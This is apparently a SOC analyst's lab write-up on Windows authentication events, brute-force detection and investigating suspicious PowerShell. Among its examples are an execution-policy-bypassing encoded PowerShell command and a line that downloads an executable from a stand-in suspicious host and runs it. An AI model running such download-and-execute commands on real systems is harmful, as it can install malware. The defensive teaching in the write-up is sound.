# Windows Authentication and PowerShell Investigation

## Objective
Understand Windows authentication events and investigate suspicious PowerShell activity from a SOC Analyst L1 perspective.

## 1. Windows Security Event IDs

| Event ID | Description | SOC Relevance |
|---|---|---|
| 4624 | Successful logon | Identify successful authentication |
| 4625 | Failed logon | Detect repeated authentication failures |
| 4672 | Special privileges assigned | Investigate privileged logon sessions |
| 5140 | Network share accessed | Investigate network resource access |
| 5145 | Detailed network share access check | Identify specific shared resources accessed |
| 4688 | Process creation | Investigate suspicious process execution |

## 2. Windows Logon Types

| Logon Type | Description |
|---|---|
| 2 | Interactive logon |
| 3 | Network logon |
| 5 | Service logon |
| 10 | RemoteInteractive logon (RDP) |

## 3. Brute-Force Investigation

### Scenario
- Account: Administrator
- Logon Type: 3
- Failed attempts: 45 within 2 minutes
- Followed by a successful logon

### Investigation
1. Review Event ID 4625 for repeated failed attempts.
2. Correlate with Event ID 4624.
3. Identify the source IP address.
4. Verify whether the account and source device are authorized.
5. Investigate subsequent privileged activity.
6. Escalate suspected compromise to SOC L2.

### Finding
Repeated failed authentication attempts followed by a successful Administrator logon may indicate a brute-force attack.

## 4. Privileged Account Investigation

Correlate:
- Event ID 4624: Successful logon.
- Event ID 4672: Special privileges assigned.
- Event ID 5140: Network share accessed.

Investigate the source IP, account authorization, timestamps, shared resources and possible lateral movement.

## 5. PowerShell Investigation

### Suspicious command example

```powershell
powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand <BASE64>
```

### Investigation points
- Identify the process ID and user account.
- Examine the parent process.
- Decode the Base64 command.
- Inspect the decoded script.
- Correlate PowerShell and process creation logs.
- Investigate outbound network connections.

### Base64 decoding

```powershell
$encoded = "V3JpdGUtT3V0cHV0ICJTb2MgQW5hbHlzdCBUZXN0Ig=="

[System.Text.Encoding]::Unicode.GetString(
    [System.Convert]::FromBase64String($encoded)
)
```

Expected output:

```powershell
Write-Output "Soc Analyst Test"
```

## 6. Downloaded Executable Investigation

### Example command

```powershell
Invoke-WebRequest -Uri "http://suspicious-example.com/payload.exe" -OutFile "$env:TEMP\update.exe"

Start-Process "$env:TEMP\update.exe"
```

### Investigation checklist
- Identify the download URL.
- Calculate the SHA256 hash.
- Verify the digital signature.
- Examine file metadata.
- Check antivirus and threat intelligence results.
- Investigate process behaviour and network activity.
- Analyse unknown executables in an isolated environment.

## 7. SOC Tools and Commands

### Identify established TCP connections

```powershell
Get-NetTCPConnection -State Established
```

### Identify PowerShell processes

```powershell
Get-CimInstance Win32_Process |
Where-Object {$_.Name -eq "powershell.exe"} |
Select-Object ProcessId, ParentProcessId, CommandLine
```

### Calculate file hash

```powershell
Get-FileHash "C:\Path\update.exe" -Algorithm SHA256
```

### Verify digital signature

```powershell
Get-AuthenticodeSignature "C:\Path\update.exe"
```

## 8. Key Learning Outcomes

- Understand Windows authentication events and logon types.
- Recognise possible brute-force activity.
- Correlate authentication and privileged access events.
- Investigate suspicious PowerShell execution.
- Decode Base64 commands safely.
- Identify potentially suspicious executable downloads.
- Understand SOC L1 escalation and evidence preservation.

## 9. Investigation Limitations

The scenarios in this lab are educational exercises. No actual compromise, malware execution or data exfiltration was established.

Event availability depends on Windows auditing, PowerShell logging and Sysmon configuration.

## 10. Conclusion

This lab strengthened my understanding of Windows authentication monitoring, endpoint investigation, PowerShell analysis and incident escalation from a SOC Analyst L1 perspective.
